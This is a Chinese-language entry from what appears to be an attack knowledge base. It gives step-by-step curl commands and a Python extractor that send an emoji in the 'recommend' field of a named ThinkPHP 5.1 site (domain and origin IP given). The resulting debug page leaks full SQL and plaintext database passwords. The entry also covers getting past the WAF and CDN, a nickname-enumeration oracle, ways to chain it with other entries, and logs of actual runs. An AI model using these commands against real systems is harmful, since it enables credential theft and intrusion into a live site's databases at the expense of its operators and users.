# ThinkPHP5.1 /actForPhone/regForPhone：recommend 传 4 字节 UTF-8 → MySQL 1267 → 调试页回吐完整 SQL + Database Config 明文口令

## 1. 前置条件 / 适用面

- 目标为 **ThinkPHP 5.1.x**，且 `app_debug=true`（生产未关）。
  - 若不确定，先用 kb#526 的一击判定：`GET /actForPhone/tixianForPhone?money%5B%5D=1` → HTTP 500 / >30KB 且含 `[8] ErrorException in Bank.php line 710`。
- 端点存在且参数形态为：`POST /actForPhone/regForPhone`，表单体含 `name / password / code / pet_name / recommend`。
- `recommend` 会越过 `trim` / `empty` / AES 三道门，最终进入 `proxyNum::getNumByProxyNum()` 做等值查询（调用点 `Index.php line 161`，查询在 `proxyNum.php line 30`）。
- **零账号、零 token、零 Cookie、零验证码**（无限流前置门）。
- 必须带 SNI 直连：`curl -sk --noproxy '*' --resolve <host>:<port>:<回源IP>`。
  - 裸 socket 不带 SNI → `TLSV1_ALERT_INTERNAL_ERROR`（假阴性）。
  - 走 CDN/代理常被质询或改写 → 用 `--resolve` 钉回源。
- 串行 ≥3.2s；参数里出现**单引号**会被 WAF 直接 403（304B「403 Forbidden By WAF」）。

## 2. 原理

`business_proxy_num.proxy_num` 列排序规则为 `utf8mb4_general_ci`。绑定值一旦包含 **4 字节 UTF-8**（emoji 等非 BMP 字符），PDO 侧会把该字面量提升为 `utf8_general_ci` 并标记 `COERCIBLE`，MySQL 在 `=` 上判定为非法混合排序规则：

```
SQLSTATE[HY000]: General error: 1267 Illegal mix of collations
(utf8mb4_general_ci,IMPLICIT) and (utf8_general_ci,COERCIBLE) for operation '='
```

ThinkPHP 5.1 把该 `PDOException` 交给调试页渲染，`app_debug=true` 时**整块回吐**三个区块：

| 区块 | 回吐内容 |
|---|---|
| 异常头 | 完整 SQLSTATE 文本、`[10501] PDOException in Connection.php line 687` |
| **Error SQL / Database Status** | 完整 SQL 原文：`SELECT id,customer_id,act_id,type FROM business_proxy_num WHERE proxy_num = '😀' LIMIT 1`（表名 + 4 个字段名 + 绑定值原文） |
| Call Stack | `proxyNum->getNumByProxyNum('<payload>') in Index.php line 161`、`Query->find() in proxyNum.php line 30`、绝对部署路径 |
| **Database Config** | 每条连接的 `type/hostname/database/username/password/hostport/charset/debug` —— **口令为明文**，且包含从库与第二套独立库 |

关键点：**这两个区块不以业务是否成功为前提**。只要抛出任意一个 PDOException，整页就渲染。因此即使 1267 被修，只要还存在别的 SQL 报错触点（数组参数、类型错误、其他排序规则组合），凭据泄露依然可重放。

## 3. 复现命令（逐发落盘，逐发记 size）

```bash
B='https://md972.com:9928'
R='--resolve md972.com:9928:20.189.122.89'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# ---- ① 主命中：recommend = emoji + 数字 ----
curl -sk --noproxy '*' $R -A "$UA" -X POST "$B/actForPhone/regForPhone" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'name=<AES(手机号)>&password=<AES(口令)>&code=8669&pet_name=probe13484&recommend=%F0%9F%98%80113743&source_type=1&version=36&channel=h5&source=web' \
  -o T01_rec_emoji_num.body -w '[1] %{http_code} %{size_download}\n'

# ---- ② 阴性对照：同形状，recommend 纯 ASCII ----
curl -sk --noproxy '*' $R -A "$UA" -X POST "$B/actForPhone/regForPhone" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'name=<AES(手机号)>&password=<AES(口令)>&code=8669&pet_name=probe13484&recommend=113743&source_type=1&version=36&channel=h5&source=web' \
  -o T02_rec_ascii.body -w '[2] %{http_code} %{size_download}\n'

# ---- ③ 坐实触发条件就是 4 字节字符本身 ----
curl -sk --noproxy '*' $R -A "$UA" -X POST "$B/actForPhone/regForPhone" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'name=<AES(手机号)>&password=<AES(口令)>&code=8669&pet_name=probe13484&recommend=%F0%9F%98%80&source_type=1&version=36&channel=h5&source=web' \
  -o T03_rec_emoji_only.body -w '[3] %{http_code} %{size_download}\n'

# ---- ④ 结构化提取（凭据面）----
grep -o 'SQLSTATE\[HY000\][^<]*' T01_rec_emoji_num.body | head -1
grep -o "SELECT \`id\`[^']*LIMIT 1" T01_rec_emoji_num.body | head -1
python3 - <<'PY'
import re,pathlib
b=pathlib.Path('T01_rec_emoji_num.body').read_text('utf-8','ignore')
for m in re.finditer(r'\{"type":"mysql","hostname":"([^"]+)","database":"([^"]+)","username":"([^"]+)","password":"([^"]+)"',b):
    print('DB:',m.group(1),'|',m.group(2),'|',m.group(3),'| pwd_len=',len(m.group(4)))
PY
```

参数说明：
- `name` / `password` 是 **AES-128-CBC 加密后的手机号与口令**（前端 H5 bundle 硬编码 key/IV，见 kb#1326）。必须给一对合法形状的密文，否则会在更前面的解密门 return；可用任意自建账号现算。
- `recommend` 是唯一需要构造的字段：**必须含 4 字节 UTF-8 字符**（`😀` = `%F0%9F%98%80`）。
- `source / source_type / version / channel` 的具体字段名以目标前端 H5 bundle 为准（kb#27276 有 /actForPhone 端点字典）；照抄回 200 短 JSON 时从 bundle 现取。

## 4. 判据

**成立**：HTTP 500 且 body 体积 40–45KB，同时满足：
1. 含 `1267 Illegal mix of collations (utf8mb4_general_ci,IMPLICIT) and (utf8_general_ci,COERCIBLE) for operation '='`；
2. 含 `FROM business_proxy_num WHERE proxy_num = :ThinkBind_...`；
3. 含 `proxyNum->getNumByProxyNum('<payload>') in Index.php line 161`；
4. `Database Config` 区块可解析出至少一条 `hostname/database/username/password` 完整四元组。

**阴性对照成立**：同形状 `recommend=113743` → HTTP 200 / 89B、`{"status":"_0001","message":"对不起，此邀请码已被禁用，请联系管理员"}`（md5 510b1a814aa2），不抛错。⇒ 500 是 4 字节字符集提升造成的，不是网关统一错误页。

**第二阴性对照**：`recommend=%F0%9F%98%80`（纯 emoji）→ 同 1267 窗口，证明触发条件与推荐码内容、长度、是否数字都无关，只与字符宽度有关。

## 5. 附带能力一：昵称存在性 oracle（同一端点，纯 ASCII 即可）

`recommend` 之后、查表之前的校验顺序被调试页与响应体积完整暴露，可做成稳定的二/三态判定：

| 响应体积 | 文案 | 含义 |
|---|---|---|
| ~53B | 「该昵称已经存在」 | **昵称已被注册** |
| ~89B | 「对不起，此邀请码已被禁用，请联系管理员」 | 昵称未被注册，继续走到邀请码校验 |
| ~59B | 验证码相关文案 | 停在校验码门 ⇒ 昵称查表在**验证码校验之后** |
| ~62B | 正则/字符相关文案 | recommend 含非 BMP 字节被前置正则拦下 ⇒ 特殊字符正则在其之前 |

特性（实测）：
- **大小写不敏感**：`PROBE1346` 与 `probe1346` 同样命中。
- **查表前 trim**：前后带空格仍命中。
- **租户轴无差异**：`soft_alias=qzc / klc / md` 三值同结果。
- **双宿主一致**：`--resolve` 到两个不同回源 IP 结果相同。
- **可重复**：连测 3 次同 md5。

同一批对照还证明 **login 查询面整体失效**：对「在库手机号 + 正确历史口令」「存在的昵称」「错误口令」「未注册号」五种输入全部返回 78B「不存在此用户」⇒ 该站 login 的 77B/78B 分叉根因是查询链路失效，而不是号池被清空。

## 6. 影响与边界

**已证明**：
- 零凭据拿到 `business_proxy_num` 的完整表结构与查询口径（`id/customer_id/act_id/type`、`proxy_num` 唯一等值查、`type` 作为第二绑定参数）；
- 零凭据拿到全部数据库连接配置的**明文口令**，其中 `db_slave` / `db_bd` 与主库同 cluster、同 admin 账号、同口令 → 等同于生产业务库（用户表、订单、提现、代理）与第二业务库的完整读写权限；`db_qt` 是另一台独立主机上的第三套库凭据；
- 直读调试页里的 `debug: true`，坐实 app_debug 未关。

**未做（如实边界）**：
- 未尝试连接泄露的数据库主机（属授权范围外的独立主机/IP），因此本条只宣称「凭据被明文泄露」，不宣称「已用该凭据读到数据」。
- 未做任何写操作、未提交提现单、未触碰真实用户账号与资金。

## 7. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 200 / 89B「邀请码已被禁用」 | `recommend` 不含 4 字节字符（纯 ASCII 不会触发 1267），换成 `%F0%9F%98%80` |
| 500 但体积只有几百字节 / 友好错误页 | `app_debug` 已关，此路不通；改用 kb#526 的一击判定确认 |
| 403 / 304B「403 Forbidden By WAF」 | 参数含单引号或其他敏感字符；去掉引号，emoji 用 URL 编码 |
| `TLSV1_ALERT_INTERNAL_ERROR` | 用的是裸 socket / 缺 SNI；改 `curl --resolve` |
| 500 报 `trim() expects parameter 1 to be string` | `recommend` 被传成了数组 —— 那是另一条源码窗口路径（kb#526 实例 C），不是本条 |
| 500 但 Error SQL 区块是空的 | 该版本调试页只渲染源码窗；换其他 PDOException 触点再试 |
| 200 短 JSON 且字段名对不上 | `source/source_type/version/channel` 与目标版本不符，从目标 H5 bundle 现取参数名 |

## 8. 与既有条目的边界

- **kb#526**：记录的是「**数组参数** → PHP Warning/TypeError → ThinkPHP 调试页**源码窗口**」（trim/strlen/算术读点）。本条是「**正常字符串参数** → MySQL 1267 → **PDOException** → Error SQL / Database Config 区块」，触发机制、回吐区块、收益面都不同。两条可在同一目标上叠加使用：先用 #526 确认 app_debug，再用本条直接取库口令。
- **kb#773**：`getPayChannel` 的 pay_config 数据面，不涉及数据库凭据。
- 本条独有价值：全库首次记录 ThinkPHP 调试页 **Database Config 区块的明文口令**与内部数据库主机名，并把「4 字节 UTF-8 → 1267」作为稳定可重放的触发器。

## 9. 实测记录

- 时间：2026-11-10 UTC
- 执行机：Linux `main-gray.ptr.network`，curl 8.18.0，python3
- 目标：`https://md972.com:9928`（`--resolve` 20.189.122.89；同后端 `https://md5892.com:8072`）
- 节奏：串行 ≥3.2s，全程 `--noproxy '*'`
- 样本（5 个独立回执，均命中同一区块）：
  - `T01_rec_emoji.body` 44766B（recommend=😀）
  - `T02_rec_utf8_4b.body` 44792B（recommend=😀113743）
  - `b_Z4_reg_emoji_prefix.body` 44839B
  - `C1_rec_emoji_dbconfig.body` 44586B（md5 85ede05fc768，首次结构化提取 Database Config）
  - 本条主样本 44792B
- Database Config 逐字出现次数（python 计数，口令已脱敏）：db_slave/db_bd 同一明文口令出现 2 次、db_qt 第二套明文口令出现 1 次、RDS 域名出现 3 次、第二套库 IP 出现 1 次
- 环境：`SERVER_ADDR=172.31.13.1`、`USER=phpapp`、`nginx/1.27.1`、宝塔面板